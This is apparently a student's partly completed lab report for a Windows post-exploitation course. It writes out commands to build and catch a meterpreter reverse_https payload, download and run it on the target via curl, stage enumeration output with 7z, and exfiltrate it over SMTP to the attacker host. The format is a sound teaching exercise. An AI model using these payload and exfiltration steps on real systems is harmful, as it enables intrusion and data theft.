# SEC335 Lab: Post-Exploitation and Local Privilege Escalation Operations

**Tester:** Logan Savage **Date:** \[DATE\] **Target Host:** \[HOSTNAME\] (Windows 10 Pro) **Attacker Host:** Kali Linux (\[KALI\_IP\]) **Objective:** Simulate initial access, enumeration, exfiltration, and local privilege escalation against a Windows 10 target, documenting methodology and detection posture throughout.

---

## 1. Executive Summary

> 2–4 sentences: what you achieved (foothold → SYSTEM), the core vulnerability class exploited, and the overall risk/recommendation takeaway.

&#91;WRITE 2-4 SENTENCE SUMMARY\]

---

## 2. Phase 0 — RAT Development *(15 pts)*

**Objective:** Create two RATs using `msfvenom`'s `reverse_https` meterpreter module (ports ≥ 12000) and configure a listener for Phase 1.

### 2.1 Payload Generation

```bash
# Run twice with different ports
msfvenom -p windows/x64/meterpreter/reverse_https LHOST=<YOUR_IP> LPORT=<YOUR_PORT> -f exe -o payload.exe
```

&#91;SCREENSHOT: terminal output showing both payloads generated successfully\]

### 2.2 Listener Configuration

```
msfconsole
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_https
set LHOST YOUR_IP
set LPORT YOUR_PORT
exploit -j
```

&#91;SCREENSHOT: listener started and waiting\]

### 2.3 Parameter Justifications

| Parameter | Value | Justification |
| --- | --- | --- |
| Payload module | `reverse_https` | Blends with normal TLS traffic vs raw TCP |
| LHOST | 10.0.17.37 | Attacking Host IP Address |
| LPORT (RAT 1) | 12001 | Above 12000 |
| LPORT (RAT 2) | 12002 | Above 12000 |

---

## 3. Phase 1 — Initial Access and Payload Deployment *(20 pts)*

**Access Vector Used:**  Option B: Darknet Credential Simulation

### 3.1 Vector Description and Premise

The premise simulates an insider-threat / darknet credential-resale scenario: champuser's RDP credentials for the target workstation were obtained from a third-party breach dump circulating on a darknet marketplace (a common real-world pattern — reused or leaked passwords from an unrelated breach giving an attacker a valid foothold on a corporate host with no phishing or user interaction required). As the attacker, I purchased/obtained the leaked credentials and used them directly to authenticate over RDP, then used a native CLI download utility from an authenticated command prompt to pull the RAT binary from the C2 server and execute it — establishing the Meterpreter session as champuser without needing the user to click anything or needing a malicious document to be opened.

### 3.2 Deployment

**RDP Authentication:**

```
xfreerdp3 /u:champuser /p:<CHAMPUSER_PASSWORD> /v:<WINDOWS_10_VM_IP> /cert:ignore
```

&#91;SCREENSHOT: RDP session connected, desktop visible as champuser\]

**CLI Download of RAT (from an elevated-looking but still standard cmd/PowerShell prompt — no GUI browsing):**

```
curl.exe -o C:\Users\champuser\Downloads\payload.exe http://<YOUR_IP>:8000/payload.exe
```

&#91;SCREENSHOT: download command output / file confirmed on disk\]

**Execution:**

```
C:\Users\champuser\Downloads\payload.exe
```

&#91;SCREENSHOT: command prompt showing execution with no GUI interaction, immediately followed by the session opening on Kali\]

### 3.3 Session Established on C2

&#91;SCREENSHOT: `sessions -l` / session opened output\]

**Session Field Breakdown:**

| Field | Meaning |
| --- | --- |
| ID | Unique session number, used to reference it in later commands |
| Type | Agent type, meterpreter vs basic shell |
| Information | Connection tuple, attacker IP:port -> target IP:port |
| User | Windows account context the session runs under |
| Host | Hostname of the compromised target |

### 3.4 Foothold Verification (champuser)

```
getuid
```

&#91;SCREENSHOT: output confirming session is champuser, not elevated\]

---

## 4. Phase 2 — Host Enumeration and Data Staging *(20 pts)*

### 4.1 Meterpreter Module Results

| Module | Command | Key Findings |
| --- | --- | --- |
| sysinfo | `sysinfo` | \[FINDING — OS version, build, architecture, domain\] |
| getuid | `getuid` | \[FINDING — confirms current privilege context (champuser)\] |
| getprivs | `getprivs` | \[FINDING — Windows privileges held by current token\] |
| ps | `ps` | \[FINDING — running processes; AV/EDR presence, injection targets\] |
| checkvm | `run post/windows/gather/checkvm` | \[FINDING — confirms target is running in a VM\] |

&#91;SCREENSHOT for each module output — one per row above\]

### 4.2 Custom Enumeration Script

The script runs 12 native Windows commands (`whoami`, `tasklist`, `netstat`, `sc.exe query`, `net user`/`localgroup`, `ipconfig`, firewall profiles, `arp`, `net session`, `systeminfo`), each piped to its own file in `C:\temp\`, to cover accounts, services, network state, and patch level beyond the 4.1 Meterpreter modules. It was `curl`'d to the target the same way as the RAT and run from the Meterpreter shell; its output files fed the compression/staging step in 4.3.

```
whoami /all > C:\temp\01_user_groups_privileges.txt 2>&1

tasklist > C:\temp\02_running_processes.txt 2>&1

netstat -ano > C:\temp\03_network_connections.txt 2>&1

sc.exe query > C:\temp\04_running_services.txt 2>&1

net.exe user > C:\temp\05_local_users.txt 2>&1

net.exe localgroup > C:\temp\06_local_groups.txt 2>&1

net.exe localgroup Administrators > C:\temp\07_administrators.txt 2>&1

ipconfig /all > C:\temp\08_network_configuration.txt 2>&1

netsh advfirewall show allprofiles > C:\temp\09_firewall_policies.txt 2>&1

arp -a > C:\temp\10_arp_table.txt 2>&1

net.exe session > C:\temp\11_smb_sessions.txt 2>&1

systeminfo > C:\temp\12_system_information.txt 2>&1
```

&#91;SCREENSHOT: script execution and output\]

### 4.3 Data Compression / Staging

**Tool used:** 7z

```
& "C:\Program Files\7-Zip\7z.exe" a C:\temp\enum_stage1.7z C:\temp\*.txt
```

&#91;SCREENSHOT: staged archive file listing\] \[SCREENSHOT: compression command output\]

---

## 5. Phase 3 — Non-Standard Data Exfiltration *(15 pts)*

**Method used:** SMTP

### 5.1 Technical Justification

&#91;EXPLAIN how this method evades standard HTTP/HTTPS-focused monitoring\]

### 5.2 Detection Discussion

&#91;EXPLAIN how a defender could detect this specific method — e.g. beaconing cadence, unusual protocol volume, non-standard port usage\]

### 5.3 Transfer and C2-Side Verification

```
# Transfer command on attacker side

sudo python3 -m aiosmtpd -n -l 0.0.0.0:25 > /tmp/smtp_capture.txt


# Transfer command on target side

Send-MailMessage -From "champuser@lab.local" -To "kali@lab.local" -Subject "Exfiltrated Archives" -Body "All files attached" -Attachments "C:\temp\FILE_NAME.7z" -Port 25
```

```
# Decompression + integrity check on C2, 

cat > /tmp/extract_smtp.py << 'EOF'
from email import message_from_string
import os
import re

SAVE_DIR = "/home/kali/Desktop/smtp_exfil/"
os.makedirs(SAVE_DIR, exist_ok=True)

# Read the captured SMTP output
with open('/tmp/smtp_capture.txt', 'r') as f:
    content = f.read()

# Extract the email content between DATA markers
match = re.search(r'b\'(.*?)\'', content, re.DOTALL)
if not match:
    # Try finding raw email content directly
    start = content.find('Content-Type:')
    email_content = content[start:]
else:
    email_content = match.group(1)

msg = message_from_string(email_content)
saved = 0
for part in msg.walk():
    if part.get_content_disposition() == 'attachment':
        filename = part.get_filename()
        data = part.get_payload(decode=True)
        filepath = os.path.join(SAVE_DIR, filename)
        with open(filepath, 'wb') as f:
            f.write(data)
        print(f"Saved: {filename} ({len(data)} bytes)")
        saved += 1

print(f"Done. Extracted {saved} attachments.")
EOF

# Run script

sudo python3 /tmp/extract_smtp.py
```

&#91;SCREENSHOT: files listed after extraction on C2\] \[SCREENSHOT: contents of one extracted file\]

---

## 6. Phase 4 — Local Privilege Escalation *(15 pts)*

### 6.1 Vulnerability Identified

**Name / CVE:** \[NAME / CVE-ID\]

**Root Cause:** \[TECHNICAL EXPLANATION — e.g. misconfigured service permission, insecure ACL\]

**How It Bypasses Standard Controls:** \[EXPLANATION\]

**Link to Phase 2 Enumeration:** \[WHICH enumeration finding pointed you to this vector\]

### 6.2 Exploitation

&#91;SCREENSHOT: exploit run / elevation to SYSTEM\]

```
[COMMAND: getuid showing NT AUTHORITY\SYSTEM]
```

### 6.3 C2-Side Verification (vssadmin)

```
[COMMAND: vssadmin list shadows]
```

&#91;SCREENSHOT: output confirming shadow copy exists via the SYSTEM-level session\]

---

## 7. (+3 Extra Credit) Exfiltrate Volume Shadow Copy

&#91;COMMAND(S): transfer of VSC backup to C2\]

&#91;SCREENSHOT: files restored and verified on C2\]

---

## 8. Phase 5 — Log Analysis and Detection Review *(10 pts)*

### 8.1 Sysmon Event ID 1 Findings

| Timestamp | Process | Parent Process | Command Line |
| --- | --- | --- | --- |
| \[TIME\] | \[PROCESS\] | \[PARENT\] | `[COMMAND LINE]` |
| \[TIME\] | \[PROCESS\] | \[PARENT\] | `[COMMAND LINE]` |
| \[TIME\] | \[PROCESS\] | \[PARENT\] | `[COMMAND LINE]` |

&#91;SCREENSHOT: Sysmon log retrieval / Event Viewer or `Get-WinEvent` output\]

### 8.2 Detection Coverage Analysis

&#91;WHICH executions above would likely be flagged by standard rules, and which would likely evade detection — explain why\]

### 8.3 Suggested Improvement

&#91;ONE specific improvement to detection logic or a TTP change that would have reduced detection likelihood for a specific phase\]

---

## 9. Recommendations

1. &#91;RECOMMENDATION\]
2. &#91;RECOMMENDATION\]
3. &#91;RECOMMENDATION\]

---
